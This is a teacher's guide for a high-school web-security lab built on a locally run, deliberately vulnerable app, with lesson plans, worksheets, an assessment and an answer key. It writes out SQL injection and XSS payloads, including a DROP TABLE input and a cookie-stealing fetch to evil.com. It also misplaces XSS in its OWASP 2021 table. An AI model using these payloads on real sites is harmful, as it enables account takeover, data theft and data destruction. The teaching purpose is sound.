# TripleThreat Security Lab -- Classroom Guide

Everything a teacher needs to run this lab as a 3-5 day assignment in a high school coding or CS class. Lesson plans, worksheets, answer key included.

---

## Teacher's Guide

### What This Lab Teaches

Here's what the lab actually covers and how:

| CS Concept                    | How the Lab Teaches It                                      |
|-------------------------------|-------------------------------------------------------------|
| How databases work            | Students see actual SQL queries being built and executed     |
| Input validation              | Students exploit unvalidated input, then see validation fix it |
| Authentication & authorization | Login bypass (authentication), IDOR (authorization)        |
| Data security                 | Plain-text vs. hashed passwords, side by side               |
| Pattern matching (regex)      | Detection engine uses 35 regex signatures to catch attacks  |
| Client-server architecture    | Students see how the browser sends data to the server       |
| Ethical reasoning              | Discussion of responsible disclosure and legal boundaries   |

### Suggested Class Time

**3 to 5 class periods** (45-50 minutes each). The core material fits in 3 days; Days 4 and 5 cover advanced topics and the final assessment.

| Day | Topic                          | Duration  |
|-----|--------------------------------|-----------|
| 1   | Introduction to Web Security   | 45 min    |
| 2   | Understanding Attacks          | 45 min    |
| 3   | XSS and IDOR                  | 45 min    |
| 4   | Defense and Detection          | 45 min    |
| 5   | Assessment and Wrap-Up         | 45 min    |

### Prerequisites for Students

- Basic Python knowledge (variables, strings, functions)
- Basic HTML knowledge (tags, forms, what a web page is)
- Understanding of what a database is (stores information in tables with rows and columns)
- No security background required

### Classroom Setup

1. **Install before class.** The app runs entirely locally -- no internet is needed after initial setup.
2. Each student needs their own machine (or pairs can share).
3. Install Python 3.10+ and Node.js 18+ on each machine.
4. Run the following once per machine:

```bash
cd attack-defend-lab
python -m venv venv
source venv/bin/activate        # On Windows: venv\Scripts\activate
pip install flask bcrypt
cd frontend && npm install && npm run build && cd ..
```

5. Students start the app with:

```bash
source venv/bin/activate
python app.py
```

6. Open a browser to **http://localhost:5000/app/**
7. Default login credentials: `admin` / `password123`

**Tip:** Pre-install everything on each machine before Day 1. Test that the app starts and loads in the browser.

### Safety Discussion Points

Before students touch the lab, have an explicit conversation about:

1. **Legal boundaries.** Accessing a computer system without permission is a crime (Computer Fraud and Abuse Act in the US, similar laws worldwide). This lab is permission-granted; real websites are not.

2. **Ethics of hacking.** The same skills used to break into systems are used to defend them. The difference is permission and intent.

3. **Responsible disclosure.** If you find a vulnerability in a real system, report it to the owner. Many companies have bug bounty programs that pay for reports.

4. **This lab only.** The techniques demonstrated here must only be used in this controlled environment. Never test these on school systems, other students' devices, or any external website.

5. **No real data.** Never enter real passwords or personal information into this lab.

---

## Lesson Plan

### Day 1: Introduction to Web Security (45 min)

#### Warm-Up (5 min)

Ask the class: **"What happens when you type your password on a website and click 'Log In'?"**

Collect answers on the board. Most students will say something like "it checks if the password is right." Push further: *How* does it check? Where is the password stored? What does "checking" actually look like?

Explain that the website sends the username and password to a server, which builds a database query to look up the account. Show this on the board:

```sql
SELECT * FROM users WHERE username='admin' AND password='password123'
```

#### Demo (10 min)

1. Start the app and open it in the browser (http://localhost:5000/app/).
2. Show the mode selector. Explain: "This app can run in three modes. We're starting in Vulnerable mode -- this means the code has security holes on purpose."
3. Log in normally with `admin` / `password123`. Show the dashboard.
4. Log out.

#### Activity 1: Your First SQL Injection (15 min)

**Instructions for students:**

1. Go to the login page.
2. Make sure the mode is set to **Vulnerable**.
3. In the **Username** field, type exactly: `' OR '1'='1' --`
4. In the **Password** field, type anything (e.g., `whatever`).
5. Click **Log In**.

**What happened?** You logged in as admin without knowing the password.

**Teacher explanation:** Show the Query Visualizer tab in the Lab. Enter the same injection payload and show the two queries side by side:

```sql
-- What the vulnerable code built:
SELECT * FROM users WHERE username='' OR '1'='1' --' AND password_plain='whatever'

-- What the secure code would build:
SELECT * FROM users WHERE username = ?
-- Parameters: ["' OR '1'='1' --"]  (treated as a literal string, not SQL)
```

Walk through why `OR '1'='1'` makes the query return all users, and why `--` comments out the password check.

#### Discussion (10 min)

- Why did this work? (The code trusted user input as part of the SQL command)
- What is SQL? (A language for talking to databases)
- What is a query? (A question you ask the database)
- What would happen if a real website had this vulnerability? (Anyone could log in as any user, access all data, potentially delete the database)

#### Wrap-Up (5 min)

Switch to **Secure** mode. Try the same SQL injection. It fails. Briefly explain: "Tomorrow we'll look at more attacks and understand what changed."

#### Homework

Write down 3 websites you use that have login forms. For each one, answer: What would happen if that website were vulnerable to SQL injection? What data could an attacker access?

---

### Day 2: Understanding Attacks (45 min)

#### Review (5 min)

Quick review: What is SQL injection? Why does it work? (The code puts user input directly into a SQL command instead of treating it as data.)

#### Activity 2: Attack Simulator (20 min)

**Instructions for students:**

1. Log in (use `admin` / `password123`).
2. Make sure mode is **Vulnerable**.
3. Go to the **Lab** page and open the **Attack Simulator** tab.
4. There are 8 pre-built attack payloads. Launch each one by clicking the attack button.
5. For each payload, record the following in **Worksheet 2**:

| Payload Name | Category | CVSS Score | Result (Success/Fail) | What it did |
|-------------|----------|------------|----------------------|-------------|
| ...         | ...      | ...        | ...                  | ...         |

6. After testing all 8 in Vulnerable mode, switch to **Secure** mode.
7. Run all 8 attacks again. Record the results in the "Secure mode" column.

**Teacher note:** Walk around the room. Make sure students understand that CVSS scores indicate severity (0-10, where 10 is the worst). A score of 9.8 means the vulnerability is almost as bad as it gets.

#### Activity 3: Blind SQL Injection (10 min)

**Instructions for students:**

1. Open the **Blind SQLi** tab.
2. In Vulnerable mode, try these probes:
   - `admin` (normal -- should say "found")
   - `admin' AND 1=1 --` (boolean true -- should also say "found")
   - `admin' AND 1=2 --` (boolean false -- should say "not found")
3. What just happened? The attacker can ask the database yes/no questions without seeing the actual data.

#### Discussion (5 min)

- How can attackers extract data without seeing it directly? (By asking true/false questions one bit at a time)
- Why is this dangerous even though the attacker can't see the query results? (With enough questions, they can extract every piece of data in the database)
- What changed when you switched to Secure mode? (The injection payload was treated as a literal username, not as SQL)

#### Wrap-Up (5 min)

Preview Day 3: "SQL injection attacks the *database*. Tomorrow we'll look at attacks that target *other users* through their browser."

---

### Day 3: XSS and IDOR (45 min)

#### Warm-Up (5 min)

Ask: **"Can a comment on a website be dangerous?"**

Most students will say no. Challenge them: What if the comment contained code that ran in your browser?

#### Activity 4: Stored XSS (15 min)

**Instructions for students:**

1. Make sure mode is **Vulnerable**.
2. Go to the **Comments** page.
3. Post a normal comment first (e.g., "Hello everyone").
4. Now post this comment: `<script>alert('XSS')</script>`
5. What happened? An alert box appeared. That script now runs for every user who views the comments page.
6. Try a more realistic payload: `<img src=x onerror="document.title='HACKED'">`
7. Look at the browser tab title.

**Teacher explanation:** This is called Stored XSS (Cross-Site Scripting). The malicious script is saved in the database and runs in every user's browser. In a real attack, the script would:
- Steal the user's session cookie (letting the attacker log in as them)
- Redirect them to a phishing page
- Modify what they see on the page (e.g., fake a login form)

#### Activity 5: IDOR (10 min)

**Instructions for students:**

1. Stay in **Vulnerable** mode.
2. Go to the **Profile** page. Notice the URL ends with your user ID (e.g., `/profile/1`).
3. Change the URL to `/profile/2`. What do you see?
4. Try `/profile/3`.
5. You can see other users' profiles, including their plain-text passwords.

**Teacher explanation:** IDOR stands for Insecure Direct Object Reference. The server shows you any profile you ask for, without checking if you are allowed to see it. The fix is simple: check that the logged-in user's ID matches the requested profile ID.

#### Mode Comparison (10 min)

1. Switch to **Secure** mode.
2. Try the XSS payload again in Comments. What happens? (It is blocked or rendered as text, not executed.)
3. Try accessing `/profile/2` when logged in as user 1. What happens? (You are redirected to your own profile.)

#### Discussion (5 min)

- Why is XSS dangerous? (It runs code in OTHER users' browsers)
- What is the difference between authentication and authorization? (Authentication = proving who you are. Authorization = checking what you are allowed to do.)
- Why are plain-text passwords dangerous? (If the database is stolen, every password is immediately exposed.)

---

### Day 4: Defense and Detection (45 min)

#### Activity 6: Detection Engine (15 min)

**Instructions for students:**

1. Go to the **Lab** page, **Detection Engine** tab.
2. Test the following inputs and record results in **Worksheet 4**:

| Input                          | Risk Score | Risk Level | Signatures Fired |
|-------------------------------|-----------|------------|------------------|
| `hello`                       |           |            |                  |
| `' OR '1'='1' --`            |           |            |                  |
| `<script>alert(1)</script>`   |           |            |                  |
| `admin' UNION SELECT * --`   |           |            |                  |
| `1; DROP TABLE users --`     |           |            |                  |

3. How does the detection engine work? (It uses pattern matching -- regex -- to look for known attack patterns.)

**Teacher explanation:** This is how intrusion detection systems (IDS) work in the real world. They maintain a library of known attack patterns (signatures) and check every input against them. The 35 signatures in this app cover SQL injection, XSS, and other attack types. Each signature has a weight; the total score determines the risk level.

#### Activity 7: Second-Order Injection (15 min)

**Instructions for students:**

1. Switch to **Vulnerable** mode.
2. Go to the **Lab** page, **Second-Order** tab.
3. **Stage 1:** Set your display name to `' OR '1'='1' --` and click Store.
4. Notice: the storage worked fine. No error, no injection. The display name was saved safely using a parameterized query.
5. **Stage 2:** Click the "Query" button. This reads your display name from the database and uses it in a *new* query.
6. What happened? The stored payload fired in the second query.

**Teacher explanation:** This is the key insight: data from your own database is NOT automatically safe. If the first query stores data safely but the second query uses it unsafely, the attack still works. Every query needs protection, not just the ones that handle direct user input.

#### Group Activity: Design Your Own Signature (10 min)

In groups of 2-3, students design a detection signature:

1. Think of a new attack pattern (or a variation of one you have seen).
2. Write a description of what it detects.
3. Write the pattern in plain English (you don't need to know regex).
4. Assign it a weight from 1 (low risk) to 10 (critical).
5. Share with the class.

#### Wrap-Up (5 min)

Preview Day 5: Tomorrow is the final assessment. Review your worksheets and the glossary.

---

### Day 5: Putting It All Together (45 min)

#### Activity 8: Final Assessment (25 min)

Students complete the Final Assessment (see below). They may use the lab but not each other's work.

#### Class Discussion (15 min)

After the assessment, discuss as a class:

- What surprised you most about these vulnerabilities?
- Which vulnerability do you think is most dangerous in the real world? Why?
- What would you do differently if you were building a login system?
- Has this changed how you think about the websites you use every day?

#### Career Connections (5 min)

- **Bug bounty programs:** Companies like Google, Microsoft, and Apple pay people to find and report vulnerabilities. Top researchers earn six figures.
- **Penetration testing:** Professional "ethical hackers" who are hired to attack companies and find weaknesses before criminals do.
- **Security engineering:** Building the defenses. Writing the parameterized queries, implementing rate limiting, designing detection systems.
- **Incident response:** The team that responds when a breach happens. They figure out what happened, how to stop it, and how to prevent it next time.

---

## Student Worksheets

### Worksheet 1: SQL Injection Lab

**Name:** _________________ **Date:** _________________

#### Part A: Normal Login

1. Open the app and make sure it is in **Vulnerable** mode.
2. Log in with username `admin` and password `password123`.
3. Did the login succeed? _______

4. Log out. Now try username `admin` and password `wrongpassword`.
5. Did the login succeed? _______

6. In your own words, what do you think the server did to check your password?

   _____________________________________________________________

   _____________________________________________________________

#### Part B: SQL Injection Attack

7. Log out. In the username field, enter: `' OR '1'='1' --`
8. In the password field, enter: `anything`
9. Did the login succeed? _______
10. What username are you logged in as? _______

11. Go to the **Lab** page, **Query Visualizer** tab. Enter the same injection payload.

12. Write down the **vulnerable query** that was built:

    _____________________________________________________________

    _____________________________________________________________

13. Write down the **secure query** that would have been built:

    _____________________________________________________________

14. Circle the part of the vulnerable query that the attacker injected.

15. Why does `OR '1'='1'` make the query return results?

    _____________________________________________________________

    _____________________________________________________________

16. What does `--` do at the end of the injection?

    _____________________________________________________________

#### Part C: Understanding the Fix

17. Switch to **Secure** mode.
18. Try the same SQL injection: `' OR '1'='1' --` as username.
19. Did the login succeed? _______

20. In your own words, explain why the attack failed in Secure mode:

    _____________________________________________________________

    _____________________________________________________________

    _____________________________________________________________

---

### Worksheet 2: Attack and Defense Comparison

**Name:** _________________ **Date:** _________________

Use the **Attack Simulator** tab. Run each payload in Vulnerable mode, then in Secure mode.

| # | Payload Name | Category | CVSS Score | Vulnerable Result | Secure Result | What Defense Stopped It? |
|---|-------------|----------|------------|------------------|---------------|-------------------------|
| 1 |             |          |            |                  |               |                         |
| 2 |             |          |            |                  |               |                         |
| 3 |             |          |            |                  |               |                         |
| 4 |             |          |            |                  |               |                         |
| 5 |             |          |            |                  |               |                         |
| 6 |             |          |            |                  |               |                         |
| 7 |             |          |            |                  |               |                         |
| 8 |             |          |            |                  |               |                         |

**Questions:**

1. How many payloads succeeded in Vulnerable mode? _______

2. How many payloads succeeded in Secure mode? _______

3. Which payload had the highest CVSS score? _______ What does that score mean?

   _____________________________________________________________

4. Pick one payload that succeeded in Vulnerable mode but failed in Secure mode. Explain what changed:

   _____________________________________________________________

   _____________________________________________________________

   _____________________________________________________________

5. CVSS scores rate severity from 0 to 10. A score of 9.8 is labeled "Critical." Why do you think authentication bypass attacks receive such high scores?

   _____________________________________________________________

   _____________________________________________________________

---

### Worksheet 3: XSS and IDOR Investigation

**Name:** _________________ **Date:** _________________

#### Part A: Stored XSS

1. Set mode to **Vulnerable**. Go to the **Comments** page.

2. Post a normal comment: "This is a normal comment."
   - Did it appear on the page? _______

3. Post this comment: `<b>Bold text</b>`
   - What happened? _______

4. Post this comment: `<script>alert('XSS')</script>`
   - What happened? _______
   - Why is this dangerous? _______________________________________________

5. In a real attack, instead of `alert()`, an attacker might use:
   ```javascript
   <script>fetch('https://evil.com/steal?cookie=' + document.cookie)</script>
   ```
   What would this do?

   _____________________________________________________________

6. Switch to **Secure** mode. Try posting `<script>alert('XSS')</script>` again.
   - What happened? _______

7. What defense mechanism prevented the XSS?

   _____________________________________________________________

#### Part B: IDOR

8. Set mode to **Vulnerable**. Go to your **Profile** page.

9. What is the URL in the address bar? _______

10. Change the number in the URL to a different user ID (try 1, 2, 3).
    - Can you see other users' profiles? _______
    - Can you see their passwords? _______

11. Why is this a security problem?

    _____________________________________________________________

    _____________________________________________________________

12. Switch to **Secure** mode. Try accessing another user's profile.
    - What happened? _______

13. What is the difference between **authentication** and **authorization**?
    - Authentication: _______________________________________________
    - Authorization: _______________________________________________

14. IDOR is a failure of which one? _______

---

### Worksheet 4: Detection Engine Analysis

**Name:** _________________ **Date:** _________________

Go to the **Lab** page, **Detection Engine** tab. Test each input and record the results.

| # | Input Tested                                 | Risk Score | Risk Level | Number of Signatures Fired |
|---|---------------------------------------------|-----------|------------|---------------------------|
| 1 | `hello world`                               |           |            |                           |
| 2 | `admin`                                     |           |            |                           |
| 3 | `' OR '1'='1' --`                          |           |            |                           |
| 4 | `<script>alert(1)</script>`                 |           |            |                           |
| 5 | `' UNION SELECT username, password FROM users --` |    |            |                           |
| 6 | `1; DROP TABLE users --`                    |           |            |                           |
| 7 | `admin' AND SLEEP(5) --`                    |           |            |                           |
| 8 | `<img src=x onerror=alert(1)>`              |           |            |                           |

**Questions:**

1. Which input had the highest risk score? _______ Why?

   _____________________________________________________________

2. Which inputs scored 0? _______ Why?

   _____________________________________________________________

3. A "false positive" is when the detector flags something safe as dangerous. Can you think of an input that might cause a false positive?

   _____________________________________________________________

4. A "false negative" is when the detector misses a real attack. Can you think of an attack that might not be caught?

   _____________________________________________________________

5. **Design Your Own Signature:**

   - Attack pattern it detects: _______________________________________________
   - Description: _______________________________________________
   - Weight (1-10): _______
   - Why did you choose that weight? _______________________________________________

---

## Final Assessment / Project

### Part A: Knowledge Check

**Multiple Choice (1 point each)**

1. SQL injection works because:
   - a) The database is not encrypted
   - b) User input is included directly in a SQL command
   - c) The password is too short
   - d) The server is running old software

2. A parameterized query prevents SQL injection by:
   - a) Encrypting the SQL command
   - b) Limiting the length of user input
   - c) Treating user input as data, not as part of the SQL command
   - d) Blocking all special characters

3. Stored XSS is dangerous because:
   - a) It crashes the server
   - b) It runs malicious code in other users' browsers
   - c) It deletes the database
   - d) It changes the user's password

4. IDOR is a failure of:
   - a) Authentication
   - b) Encryption
   - c) Authorization
   - d) Rate limiting

5. bcrypt is used for:
   - a) Encrypting network traffic
   - b) Hashing passwords before storage
   - c) Generating SQL queries
   - d) Blocking XSS attacks

6. Rate limiting prevents:
   - a) SQL injection
   - b) XSS attacks
   - c) Brute force login attempts
   - d) IDOR

7. The `--` characters in SQL injection are used to:
   - a) Start a new query
   - b) Comment out the rest of the SQL statement
   - c) Encrypt the input
   - d) Close the database connection

8. In a second-order injection, the payload:
   - a) Runs immediately when entered
   - b) Is stored safely first, then triggers in a later query
   - c) Only works on mobile devices
   - d) Requires two users to execute

9. A CVSS score of 9.8 indicates:
   - a) Low risk
   - b) Medium risk
   - c) High risk
   - d) Critical risk

10. Which of these is a secure password storage method?
    - a) Plain text in the database
    - b) Base64 encoding
    - c) bcrypt hashing with salt
    - d) Storing in a text file

**Short Answer (2 points each)**

11. Explain in 2-3 sentences how `' OR '1'='1' --` bypasses a login form.

12. What is the difference between authentication and authorization? Give one example of each.

13. Why is data from your own database not automatically safe to use in a SQL query?

14. Name two things an attacker could do with a stored XSS vulnerability.

15. Why does bcrypt use a "salt" when hashing passwords?

### Part B: Practical Lab Report

Students must complete the following and submit a written report (typed or handwritten):

1. **Demonstrate 3 different attacks** in Vulnerable mode.
   - For each attack: describe the steps you took, what input you entered, and what result you got.

2. **Explain WHY each attack works.**
   - Reference the actual query or code behavior. Use the Query Visualizer where applicable.

3. **Switch to Secure mode** and attempt the same 3 attacks.
   - Document what happened differently.

4. **Explain what defense mechanism** stopped each attack.
   - Be specific (parameterized queries, HTML escaping, authorization check, rate limiting, bcrypt).

5. **Write a 1-paragraph "security recommendation"** as if you were advising a company that hired you to test their website. What should they fix? What are the risks if they don't?

**Rubric:**

| Criteria                                  | Points |
|------------------------------------------|--------|
| 3 attacks demonstrated clearly           | 15     |
| Correct explanation of why each works    | 15     |
| Secure mode comparison documented        | 10     |
| Defense mechanisms correctly identified   | 10     |
| Security recommendation is specific and realistic | 10 |
| Writing clarity and organization         | 5      |
| **Total**                                | **65** |

### Part C: Extension (Extra Credit, up to 15 points)

Choose one:

**Option 1: Real-World Research (10 points)**
Research a real-world data breach that used one of the vulnerabilities from this lab (SQL injection, XSS, or IDOR). Write a 1-page report covering:
- What company was breached and when
- What vulnerability was exploited
- How many people were affected
- What the company should have done to prevent it

**Option 2: Write a Detection Signature (10 points)**
Write a new detection signature for the detection engine. Include:
- The attack pattern it detects (describe in plain English)
- The regex pattern (or describe the pattern precisely)
- The weight (1-10) and justification
- An example input that should trigger it
- An example input that should NOT trigger it (to avoid false positives)

**Option 3: Add a New Demo (15 points, advanced)**
Modify the application to add a new vulnerability demonstration. This requires:
- A new vulnerable function and a corresponding secure function
- A route that uses both depending on the mode
- A brief explanation of the vulnerability

---

## Glossary

| Term                    | Definition                                                                                                     |
|------------------------|---------------------------------------------------------------------------------------------------------------|
| **Authentication**      | The process of verifying who someone is (e.g., checking a username and password).                             |
| **Authorization**       | The process of checking what someone is allowed to do (e.g., can this user view that profile?).              |
| **bcrypt**              | A password hashing algorithm that is intentionally slow, making brute force attacks impractical.              |
| **Brute force**         | An attack that tries every possible password until it finds the right one.                                    |
| **Bug bounty**          | A program where companies pay people to find and report security vulnerabilities.                             |
| **Cookie**              | A small piece of data stored in the browser that the server uses to remember who you are.                    |
| **Credential stuffing** | An attack that uses stolen username/password pairs from one breach to try logging into other websites.        |
| **CVE**                 | Common Vulnerabilities and Exposures -- a public database of known security vulnerabilities, each with a unique ID. |
| **CVSS**                | Common Vulnerability Scoring System -- a 0-10 scale that rates how severe a vulnerability is.                |
| **Escaping**            | Converting special characters (like `<` and `>`) into safe representations so they display as text, not code. |
| **False positive**      | When a detection system incorrectly flags safe input as an attack.                                            |
| **Hash**                | A one-way mathematical function that converts input into a fixed-length string. You cannot reverse it to get the original input. |
| **IDOR**                | Insecure Direct Object Reference -- when an application lets users access resources by changing an ID in the URL without checking permissions. |
| **Injection**           | An attack where untrusted data is sent to an interpreter as part of a command or query.                      |
| **OWASP**               | Open Worldwide Application Security Project -- a nonprofit that publishes the Top 10 list of web application security risks. |
| **Parameterized query** | A SQL query that uses placeholders (`?`) for user input, so the database treats input as data, never as code. |
| **Payload**             | The attack data or code that an attacker sends to exploit a vulnerability.                                    |
| **Penetration testing** | Authorized simulated attacks on a system to find vulnerabilities before real attackers do.                    |
| **Rate limiting**       | Restricting how many requests a user can make in a given time period (e.g., 5 login attempts per minute).    |
| **Regex**               | Regular expression -- a pattern-matching language used to search text for specific sequences of characters.   |
| **Salt**                | Random data added to a password before hashing, so identical passwords produce different hashes.              |
| **Sanitization**        | Cleaning or filtering user input to remove or neutralize potentially dangerous content.                       |
| **Session**             | A server-side record that tracks a logged-in user across multiple requests. Identified by a session cookie.  |
| **Signature**           | A known pattern that matches a specific type of attack, used by detection systems to identify threats.        |
| **SQL**                 | Structured Query Language -- the standard language for communicating with relational databases.               |
| **SQL injection (SQLi)** | An attack where malicious SQL code is inserted into input fields to manipulate database queries.             |
| **XSS**                 | Cross-Site Scripting -- an attack where malicious JavaScript is injected into a web page and runs in other users' browsers. |

---

## Answer Key (Teacher Only)

> **This section contains answers to all worksheet questions and assessment items. Do not distribute to students.**

---

### Worksheet 1 Answers

3. Yes, the login succeeded.
5. No, the login failed.
6. The server took the username and password I entered, looked them up in the database, and checked if a matching account existed.
9. Yes, the login succeeded.
10. `admin` (the first user in the database).
12. `SELECT * FROM users WHERE username='' OR '1'='1' --' AND password_plain='anything'`
13. `SELECT * FROM users WHERE username = ?` with the parameter `' OR '1'='1' --` treated as a literal string.
14. Students should circle `' OR '1'='1' --` within the query.
15. Because `'1'='1'` is always true, and OR means the whole condition is true if either side is true. So the query returns every user.
16. `--` starts a SQL comment, which causes the database to ignore everything after it (including the password check).
17-18. (Students switch and test.)
19. No, the login failed.
20. In Secure mode, the username is sent to the database as a parameter (using a `?` placeholder), not pasted into the query string. The database treats `' OR '1'='1' --` as a literal username to search for, not as SQL code. Since no user has that username, the login fails.

### Worksheet 2 Answers

The 8 payloads should include attacks like Classic OR Bypass, Admin Comment Bypass, UNION SELECT Dump, Blind Boolean, Blind Time-Based, Stacked Query, Schema Enumeration, and Error-Based Extraction.

**Expected results:**
- Vulnerable mode: Most or all payloads succeed (authentication bypass payloads return a user; data extraction payloads return data).
- Secure mode: All payloads fail (parameterized queries prevent injection).

1. Typically 6-8 payloads succeed in Vulnerable mode.
2. 0 payloads succeed in Secure mode.
3. Classic OR Bypass and Admin Comment Bypass typically have CVSS 9.8 (Critical). This means the vulnerability allows complete authentication bypass with minimal skill.
4. Answers will vary. Key point: the secure version uses parameterized queries, so the injection payload is treated as a literal string.
5. Because authentication bypass lets an attacker access any account without credentials. This gives them full access to the system.

### Worksheet 3 Answers

2. Yes, the normal comment appeared.
3. The text appeared in bold. HTML tags were rendered.
4. An alert box appeared with the text "XSS". This is dangerous because the script runs in every user's browser when they view the comments page.
5. It would send the user's session cookie to the attacker's server. The attacker could then use that cookie to log in as the victim.
6. The comment was blocked, or the script tags were rendered as text (not executed).
7. HTML escaping (converting `<` to `&lt;` and `>` to `&gt;`) and the detection engine blocking content with a risk score >= 25.
9. URL should be something like `http://localhost:5000/app/profile/1`.
10. Yes, you can see other users' profiles. Yes, you can see their passwords (stored in plain text).
11. Any user can view any other user's private data (including passwords) just by changing a number in the URL. There is no permission check.
12. You are redirected back to your own profile. An "Access denied" message or redirect occurs.
13. Authentication: verifying who someone is (e.g., checking a password). Authorization: checking what they are allowed to do (e.g., can they view this profile?).
14. Authorization.

### Worksheet 4 Answers

Expected approximate risk scores (actual values depend on detector weights):

| # | Input                                              | Risk Score | Risk Level |
|---|----------------------------------------------------|-----------|------------|
| 1 | `hello world`                                      | 0         | Low        |
| 2 | `admin`                                            | 0         | Low        |
| 3 | `' OR '1'='1' --`                                 | 60-80     | High/Critical |
| 4 | `<script>alert(1)</script>`                        | 30-50     | Medium/High |
| 5 | `' UNION SELECT username, password FROM users --`  | 70-90     | High/Critical |
| 6 | `1; DROP TABLE users --`                           | 40-60     | Medium/High |
| 7 | `admin' AND SLEEP(5) --`                           | 50-70     | High       |
| 8 | `<img src=x onerror=alert(1)>`                     | 30-50     | Medium/High |

1. The UNION SELECT or OR bypass input typically has the highest score because it matches multiple high-weight signatures.
2. "hello world" and "admin" scored 0 because they contain no attack patterns.
3. Example false positive: an input like `Select your OR option` could partially match SQL injection signatures.
4. Example false negative: heavily obfuscated payloads, payloads using encoding (URL encoding, hex encoding), or novel attack patterns not covered by the 35 signatures.

### Knowledge Check Answers (Part A)

1. **b** -- User input is included directly in a SQL command
2. **c** -- Treating user input as data, not as part of the SQL command
3. **b** -- It runs malicious code in other users' browsers
4. **c** -- Authorization
5. **b** -- Hashing passwords before storage
6. **c** -- Brute force login attempts
7. **b** -- Comment out the rest of the SQL statement
8. **b** -- Is stored safely first, then triggers in a later query
9. **d** -- Critical risk
10. **c** -- bcrypt hashing with salt

**Short Answer Expected Responses:**

11. The payload `' OR '1'='1' --` closes the username string with the first quote, then adds an OR condition that is always true (`'1'='1'`). The `--` comments out the rest of the query, including the password check. The database returns the first user in the table.

12. Authentication is verifying identity (example: logging in with a password). Authorization is verifying permissions (example: checking that a user can only view their own profile, not other users' profiles).

13. Because the data could contain malicious SQL that was originally entered by a user. If it is placed into a new query using string concatenation, the injection fires. This is called second-order injection.

14. Any two of: steal session cookies, redirect users to phishing sites, modify page content, log keystrokes, spread malware, deface the website.

15. A salt ensures that two users with the same password get different hashes. Without a salt, attackers could use precomputed tables (rainbow tables) to crack passwords much faster.

### Common Student Mistakes and How to Address Them

| Mistake | How to Address |
|---------|---------------|
| Students think SQL injection only works on login forms | Show the blind SQLi and second-order demos -- injection can happen anywhere user input touches a query |
| Students confuse authentication and authorization | Use the lock-and-key analogy: authentication is the key (proving who you are), authorization is checking which rooms the key opens |
| Students think escaping special characters fixes SQL injection | Explain that escaping can be bypassed; parameterized queries are the correct fix because they separate code from data |
| Students do not understand why XSS is dangerous ("it just shows an alert box") | Explain that `alert()` is a harmless demo; real attacks steal cookies, redirect to phishing, or modify page content |
| Students try attacks on real websites | Have the ethics discussion again. Emphasize legal consequences. Consider having students sign an acceptable use agreement |
| Students think Secure mode means the app is fully secure | Discuss that real security is layered and ongoing. This app demonstrates common vulnerabilities, but production applications need many more protections (HTTPS, CSRF tokens, Content Security Policy, etc.) |

---

## Standards Alignment

### AP Computer Science Principles

| AP CSP Big Idea | Lab Connection |
|----------------|----------------|
| Big Idea 2: Data | Students see how data is stored in databases, how queries retrieve it, and how injection manipulates queries |
| Big Idea 3: Algorithms | Detection engine demonstrates pattern matching algorithms; scoring algorithm combines signature weights |
| Big Idea 5: Impact of Computing | Ethics discussion, real-world breach analysis, career connections |
| Big Idea 6: The Internet | Client-server communication, HTTP requests, session cookies, how browsers execute JavaScript |

### CSTA Standards (Computer Science Teachers Association)

| Standard | Lab Connection |
|----------|----------------|
| 3A-AP-13 | Create prototypes that use algorithms to solve computational problems (detection engine signatures) |
| 3A-NI-06 | Recommend security measures to address various scenarios based on factors such as efficiency, feasibility, and ethical impacts |
| 3A-NI-07 | Compare various security measures, considering tradeoffs between the usability and security of a computing system |
| 3A-IC-24 | Evaluate the ways computing impacts personal, ethical, social, economic, and cultural practices |
| 3A-IC-30 | Evaluate the social and economic implications of privacy in the context of safety, law, or ethics |

### NICE Cybersecurity Workforce Framework

| NICE Category | Lab Connection |
|---------------|----------------|
| Analyze (AN) | Students analyze attack payloads and detection signatures |
| Protect and Defend (PR) | Students compare vulnerable and secure code paths |
| Investigate (IN) | Students investigate why attacks succeed or fail |
| Securely Provision (SP) | Students learn secure coding practices (parameterized queries, hashing) |

### CompTIA Security+ Objectives (SY0-701)

| Objective | Lab Connection |
|-----------|----------------|
| 1.2 -- Threat vectors and attack surfaces | SQL injection, XSS, IDOR as attack vectors |
| 1.4 -- Analyze indicators of malicious activity | Detection engine, risk scoring, event logs |
| 2.3 -- Explain secure coding practices | Parameterized queries, input validation, output escaping |
| 2.5 -- Authentication and authorization | Login system, bcrypt hashing, IDOR authorization checks |
| 4.1 -- Apply security techniques to computing resources | Rate limiting, input sanitization, session management |

### OWASP Top 10 (2021)

| OWASP Category | Lab Demonstration |
|----------------|-------------------|
| A01: Broken Access Control | IDOR on profile pages |
| A02: Cryptographic Failures | Plain-text password storage vs. bcrypt |
| A03: Injection | SQL injection (classic, blind, second-order, UNION) |
| A07: Cross-Site Scripting | Stored XSS in comments |
| A07: Identification and Authentication Failures | No rate limiting, weak passwords |

---

*Part of TripleThreat Security Lab. See README for setup.*
